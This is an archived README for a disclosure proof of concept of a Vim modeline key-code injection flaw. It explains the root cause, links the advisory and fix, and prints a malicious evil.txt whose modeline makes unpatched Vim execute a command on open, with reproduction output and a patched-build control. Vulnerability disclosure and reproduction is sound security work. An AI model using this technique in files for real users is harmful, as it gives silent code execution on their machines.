# Snapshot locale PoC · rockmelodies/vim-modeline-rce-poc

- URL originale: https://github.com/rockmelodies/vim-modeline-rce-poc
- Preso il: 2026-12-28
- Tipo: README / metadati (repository oltre il limite ZIP locale)

## README

# CVE-2026-160591 — Vim modeline key-code injection (PoC)

Opening a text file in terminal Vim (< 9.2.1608) can execute commands chosen by the
file author, with no keystrokes and no warning, even with `modelinestrict`.

- Advisory: https://github.com/vim/vim/security/advisories/GHSA-f7c2-f595-5frh
- Fix: https://github.com/vim/vim/commit/d94aed75ce6b32b93d5f76e8a748ae1fd93ef268 (v9.2.1608)
- Full Chinese report with evidence screenshots: [report.md](report.md)

## How it works

`validate_opt_idx()` only rejects modeline options carrying `P_SECURE`/`P_NO_ML`, and only
checks the whitelist for non-negative option indexes. Key codes (`<key>` / `t_xx`) have a
negative `opt_idx` and no flags, so a modeline may set them.

`evil.txt`:

```
:call system('id > /tmp/vim_owned_test')
# vim: set <Char-89>=[2 <Char-64>=; <Char-34>=1 <Char-48>=3:
```

(the second line contains a raw 0x1b byte after `=`).

- `<Char-89>` (Y) = `ESC[2`, `<Char-64>` (@) = `;`, `<Char-34>` (") = `1`, `<Char-48>` (0) = `3`
- On startup Vim sends the cursor-position request `ESC[6n` (t_u7); a terminal answers `ESC[row;colR`.
- The reply bytes are translated to keys `Y` `@` `"` → yank line 1 into register `"` and execute it.

## Reproduce

```sh
python3 run_repro.py evil.txt
# cursor-position requests answered: 2
# marker /tmp/vim_owned_test exists: True
# content: uid=501(rocky) gid=20(staff) ...
```

Negative control with a patched build:

```sh
VIM_BIN=/path/to/vim-9.2.1608/src/vim python3 run_repro.py evil.txt   # exists: False
VIM_BIN=/path/to/vim-9.2.1608/src/vim sh errcheck.sh                  # E520: Not allowed in a modeline
```

Tested on macOS 15.8.3 with `/usr/bin/vim` 9.1 (patches 1-1752).

## Files

| file | purpose |
|------|---------|
| `evil.txt` | malicious file (raw ESC inside the modeline) |
| `run_repro.py` | pty harness: answers ESC[6n with ESC[2;1R, prints marker status |
| `errcheck.sh` | prints Vim's `v:errmsg` when the modeline is rejected |
| `report.md` | full reproduction report (Chinese) |
| `figs/fig1..5.png` | evidence screenshots (environment / file / trigger / effect / fixed control) |
